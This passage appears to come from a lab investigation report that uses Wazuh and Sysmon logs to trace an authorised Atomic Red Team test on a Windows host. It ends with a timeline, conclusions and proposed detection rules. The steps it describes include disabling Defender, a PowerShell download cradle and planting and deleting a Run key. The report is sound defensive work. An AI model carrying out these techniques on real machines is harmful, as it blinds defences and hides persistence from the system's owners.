 ├─ whoami.exe 556                                  15:55:54.177
 └─ cmd.exe 6260 /c REG DELETE … >nul 2>&1          15:55:54.462
     └─ reg.exe 1072 (0x430) → Run key DELETED      15:55:54.488
```
(The `cmd` and `reg` rows are already in S-24.)

**How we found it:**
- The registry change itself is Sysmon event **12**, *DeleteValue*.
- We searched it in **archives**, then the same search in **alerts**.

> 📷 **S-28: the deletion is in the archive**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:56:30 → 15:57:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 12 and data.win.eventdata.targetObject: *CurrentVersion*Run*`
> **Columns / do:** expand the row
> **Must show:** `eventType` (DeleteValue), `targetObject`, `image`, `processId` (1072), `utcTime`, and **no `rule.*` field**
> **Replace with:** `![S-28](screenshots/S-28_delete_in_archive.png)`

> 📷 **S-29: …but there is no alert**
> **Index:** `wazuh-alerts-*` · **Same time and query as S-28**
> **Must show:** "No results"
> **Replace with:** `![S-29](screenshots/S-29_delete_not_alerted.png)`

A second, independent source is Windows' own record of that `reg.exe` (Security 4688):

> 📷 **S-30: Windows' record of the cleanup `reg.exe`**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:56:30 → 15:57:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 4688 and data.win.eventdata.newProcessName: *reg.exe`
> **Columns / do:** expand the row
> **Must show:** `newProcessId` (0x430), `commandLine`, `parentProcessName`, `subjectLogonId`
> **Replace with:** `![S-30](screenshots/S-30_4688_reg.png)`

**What it means:**
- [Certain] The key was deleted at 15:55:54.488.
- `0x430` = 1072, so Sysmon and Windows agree it was the same `reg.exe`.
- [Likely] `subjectLogonId` is **0x11d786**, the same logon session as everything else. **Check it in S-30.**
- [Certain] **Wazuh did not alert on the deletion.** Removing persistence is how attackers clean up after themselves. This is a rule gap (§8).
- PID 6260 is the same number `TiWorker.exe` had at 15:10. That's PID reuse in action.

### Step 13, 9 December: The state today

**What happened:** we checked the endpoint directly. In PowerShell on agent-windows:
```powershell
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
Test-Path "C:\Path\AtomicRedTeam.exe"
```

> 📷 **S-31: endpoint state**
> **Where:** agent-windows, PowerShell
> **Must show:** `reg query` with **no** `Atomic Red Team` value, and `Test-Path` → **False** (your 9 Dec screenshot can be used)
> **Replace with:** `![S-31](screenshots/S-31_endpoint_state.png)`

**What it means:**
- [Certain] The key is gone, and the program it pointed to **never existed**. Even a logon would only have produced "file not found".
- The Defender exclusion and the downloaded tools in `C:\AtomicRedTeam` were **not** removed by the actor. They are still there (they're part of the lab setup).

---

## 5. Things that looked suspicious but weren't

Part of an investigation is ruling things **out**. These three came up along the way.

### 5.1 15:10:50: A burst of executables in `C:\Windows\Temp` (rule 92217)

Three minutes before step 2, a burst of 92217 alerts reported executables written to `C:\Windows\Temp\…`. That's alarming right before an antivirus change, so we checked who did it.

> 📷 **S-32: the 15:10 burst was Windows servicing**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:10:40 → 15:11:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and (data.win.eventdata.image: *DismHost.exe or data.win.eventdata.image: *TiWorker.exe)`
> **Columns / do:** add `utcTime`, `image`, `parentImage`, `user`
> **Must show:** both rows, parents `MsMpEng.exe` / `svchost.exe`, user SYSTEM
> **Replace with:** `![S-32](screenshots/S-32_windows_servicing.png)`

The evidence:
- `DismHost.exe` was started by **`MsMpEng.exe`** (PID 6004, Defender's engine) as **SYSTEM**.
- `TiWorker.exe` (Windows Modules Installer) was started by `svchost.exe`.

→ [Certain] **Defender / Windows maintaining itself**: a different account, a different session, before the actor did anything. Not part of the chain.

### 5.2 09:10 and 09:25: A 32-bit PowerShell running `secedit`

This is the wrong turn from step 2:
- 32-bit PowerShell, started by `wazuh-agent.exe` as SYSTEM;
- running `secedit /export`, `Select-String`, then `Remove-Item` of `secpol.cfg`.

→ [Certain] It's the **Wazuh agent's own security configuration check (SCA)**. It also explains alerts **92066, 92021 and 92201**, which had appeared for weeks without explanation.

### 5.3 Rule 92041, "Base64-like pattern", at level 10

92041 fired in step 10, but the value written was `C:\Path\AtomicRedTeam.exe`, a plain path. When an alert doesn't match the evidence, read the rule:
```bash
sudo grep -rn -A12 'id="92041"' /var/ossec/ruleset/rules/
```

> 📷 **S-33: the definition of rule 92041**
> **Where:** Wazuh server terminal
> **Must show:** the rule, its `<if_sid>`, and the `commandLine` pattern
> **Replace with:** `![S-33](screenshots/S-33_rule_92041.png)`

What the definition shows:
- 92041 matches the **`reg.exe` command line**, not the registry value.
- Its Base64 part is **optional**, so [Likely] *any* `reg add … /d …` matches.

→ The alert is a real catch of `reg add` from a script, **with a misleading name**. Don't let a rule name drive conclusions.

### 5.4 Noise that was correctly silenced

PowerShell writes a harmless `__PSScriptPolicyTest_*.ps1` file every time it starts. Tuning rule **100110** (Phase H) was written to stop that alerting at level 15. The storm in step 6 was a live test of it.

> 📷 **S-34: rule 100110 working during the storm**
> **Time:** 7 Dec 2026 15:40:00 → 15:45:00
> **Archives:** `agent.name: agent-windows and data.win.eventdata.targetFilename: *PSScriptPolicyTest*` → hits
> **Alerts:** `agent.name: agent-windows and rule.id: 92213 and data.win.eventdata.targetFilename: *PSScriptPolicyTest*` → 0
> **Must show:** both results (two pictures, S-34a and S-34b, are fine)
> **Replace with:** `![S-34a](screenshots/S-34a_archive.png)` and `![S-34b](screenshots/S-34b_alerts.png)`

→ [Certain] The files are still recorded; they just don't alert.

---

## 6. Full timeline

*Event time, local UTC+5. "(arrival)" = only the arrival time was captured.*

| Time | Step | What happened | Evidence |
|---|---|---|---|
| 09:11:49 | 1 | Administrator logs on at the console (session 0x11d786) | S-01 |
| 15:10:50 | — | Defender / Windows servicing (not related) | S-32 |
| 15:13:14 | 2 | PowerShell 3408 opened from the desktop | S-02 |
| 15:13:50 | — | *Test log: test 1 starts* | outside Wazuh |
| 15:14:02 | 3 | `C:\AtomicRedTeam` excluded from antivirus | S-04, S-06 |
| 15:14:08 | 3 | **Real-time protection turned off** | S-05, S-06 |
| 15:14:57 | 3 | Settings checked | S-06 |
| 15:15–15:40 | — | Quiet | — |
| 15:40:00 | — | *Test log: test 2 starts* | outside Wazuh |
| 15:40:16 | 4 | **Script downloaded and run** (`IEX (IWR …)`) | S-08 |
| 15:40:19–15:41:05 (arrival) | 5 | 6 DNS lookups, 12 connections: GitHub, PowerShell Gallery | S-09 – S-11 |
| 15:40:27 → 15:44 | 6 | Tools written into `C:\AtomicRedTeam`, Temp, the module folder; ~90 alerts | S-12 – S-14 |
| ~15:40:38 | 7 | `csc.exe` compiles a helper | S-15 |
| 15:41:05–15:44:13 | 7 | `hostname.exe` ×5 (tool checking the machine) | S-15 |
| 15:42:17–15:43:20 | 8 | **Wazuh agent queue full twice**; events may be lost | S-16, S-17 |
| 15:44 → | 9 | Downloaded programs never run | S-18, S-19 |
| 15:51:14 | 10 | `whoami` | S-25 |
| 15:51:24 | — | *Test log: test 3 starts* | outside Wazuh |
| 15:51:49.990 | 10 | `whoami` | S-25 |
| ~15:51:50 | 10 | `cmd.exe` 5460 → `REG ADD` | S-24 |
| **15:51:50.346** | 10 | **Run key planted** → `C:\Path\AtomicRedTeam.exe` | S-22, S-23 |
| 15:51:50 → 15:55:54 | 11 | Key exists; no logon; program never runs | S-26, S-27 |
| 15:55:54.177 | 12 | `whoami` | S-25 |
| 15:55:54.462 | 12 | `cmd.exe` 6260 → `REG DELETE … >nul 2>&1` | S-24 |
| **15:55:54.488** | 12 | **Run key deleted, no alert** | S-28 – S-30 |
| 9 Dec | 13 | Key gone; program never existed | S-31 |

**How late the evidence arrived:**

| Event | Happened | Arrived | Delay |
|---|---|---|---|
| Windows servicing (§5.1) | 15:10:50.8 | ~15:10:52.3 | ~1.5 s |
| DNS `cdn.oneget.org` (step 5) | 15:40:28.7 | 15:40:44.1 | ~15 s |
| Run key planted (step 10) | 15:51:50.3 | 15:52:52.7 | ~62 s |
| Cleanup `cmd` (step 12) | 15:55:54.5 | 15:56:41.2 | ~47 s |

---

## 7. What we concluded

**The chain is real and it is one actor.** Every step from 15:13 to 15:55 comes from a single PowerShell window (PID 3408). It was opened from the desktop in a console logon by the built-in Administrator (session 0x11d786). No other account, process or remote connection took part.

**Seen with no context, it's a textbook intrusion:**
1. blind the antivirus;
2. download tools with a download cradle;
3. hide them in the excluded folder;
4. plant a Run key for persistence;
5. delete it quietly.

On the evidence alone, an analyst should escalate this as an incident.

**How far it got:**
- The tools were staged but never run.
- The persistence was planted but never fired, pointed at a file that doesn't exist, and was removed.
- The antivirus exclusion and the downloaded tools are **still in place**.

**Was it allowed?** Yes. My test log recorded each start time (15:13:50, 15:40:00, 15:51:24) **before** the matching activity, and every action matches a planned Atomic Red Team step.

So: **true positive** (the alerts were right about what happened), **authorised** (it was a test). Confidence: **high**.

> ⚠️ **The uncomfortable part:** nothing *inside* Wazuh proves authorisation. Without the test log, this is a confirmed incident. In a real SOC, "it was a test" has to be checked against a test plan or change ticket, never taken on someone's word.

**What remains uncertain:**
- About 50 seconds of possible event loss (step 8).
- 8 network connections not individually matched to DNS answers (S-11).
- The cleanup `reg.exe` logon session is still to be confirmed (S-30).

None of these would change the conclusion.

---

## 8. What Wazuh missed or got wrong

These are the actionable outputs of the investigation. They feed the open items in `wazuh_lab_part3.md`.

| # | Where in the chain | Problem | Fix |
|---|---|---|---|
| 1 | Step 3 | "Antivirus disabled" (62152) is only **level 5** | Child rule → level 12, MITRE T1562.001 |
| 2 | Step 3 | Adding an antivirus **exclusion** has no dedicated alert (only generic 62154 L5) | New rule on Defender 5007 with `Exclusions` in `newValue`, level 10 |
| 3 | Steps 3→4→10 | No rule links the stages together | Correlation: Defender change → PowerShell download → Run-key write, same host, within 60 min → level 15 |
| 4 | Step 5 | DNS lookups by PowerShell to code-hosting sites are **archive-only** | New rule (Sysmon 22, PowerShell, `raw.githubusercontent.com` / `codeload.github.com`), level 8 |
| 5 | Step 6 | Executables written into an AV-excluded folder aren't specifically flagged | New rule (Sysmon 11 under `C:\AtomicRedTeam\`, `.exe`/`.dll`), level 10 |
| 6 | Step 8 | Agent queue overflowed during a burst | Enlarge `<client_buffer>` in the windows group (defaults [Likely] 5000 / 500 eps → try 20000 / 1000); repeat the test |
| 7 | Step 10 | Run-key persistence (92302) is only **level 6** | Child rule → level 10; 12 if the value points to a user-writable or unusual path |
| 8 | Step 10 | Sysmon tags the Run key as old ID T1060 | Cosmetic; note it, or update the Sysmon config's rule names |
| 9 | Step 12 | **Run-key deletion not alerted** | New rule: Sysmon 12, DeleteValue, `\CurrentVersion\Run`, level 8, T1547.001 / T1070 |
| 10 | §5.3 | 92041 "Base64" fires on any `reg add … /d` | Child rule requiring a real Base64 run (e.g. `[A-Za-z0-9+/]{40,}`), or re-describe it |
| 11 | §5.1 | 92217 fires on Defender / Windows servicing | Level-0 child for `MsMpEng.exe` / `TiWorker.exe` writers |
| 12 | §5.2 | 92066 / 92021 / 92201 fire on Wazuh's own SCA checks | Level-0 child on `parentImage` = `wazuh-agent.exe`, user SYSTEM |

---

## 9. Investigation lessons

1. **Investigate as if you don't know it's a test.** Bring in the test log only at the verdict.
2. **Alerts first, then archives.** Most of the evidence (process starts, DNS, deletions) never became an alert.
3. **Validate, don't trust the rule name.** "Base64-like" was a plain path; "antivirus disabled" didn't say who.
4. **Pivot across logs for "who".** Defender said *what*; PowerShell 4103 said *who and how*.
5. **PID + Runspace ID tie PowerShell commands to one window.**
6. **Follow parents upward to the origin:** reg → cmd → PowerShell → explorer → logon.
7. **The logon ID connects a process to how the user got in** (`logonId` = `targetLogonId`).
8. **Check every result against what you already know.** The first "PowerShell" found was the Wazuh agent's.
9. **Group a storm, don't read it:** by process, then by folder.
10. **Match network evidence to file evidence.** Anything left over is the lead.
11. **"Not run" needs two independent logs** (Sysmon 1 and Security 4688).
12. **Persistence *set* is not persistence *used*.** Prove the trigger, the payload and the current state separately.
13. **Look for what didn't alert.** The archive shows the gaps in the rules.
14. **Event time ≠ arrival time.** The time picker filters on arrival; timelines use event time.
15. **PIDs are reused.** Use narrow windows or `processGuid`.
16. **`data.win.system.processID` is who *wrote* the log**, not who acted (except for PowerShell's own events).
17. **Security 4688 PIDs are hex.**
18. **Queue-full (203) means "no results" isn't proof** for that window.
19. **An export or screenshot only shows the columns you added.** Add them first.
20. **Never paste placeholder text into a query.** It silently returns nothing.
21. **Check every [Likely] before relying on it.** The `hostname` runs were real, not just code text.
22. **The verdict depends on something outside the SIEM.** Logs prove *what* and *who*; only an authorisation record proves *allowed*.
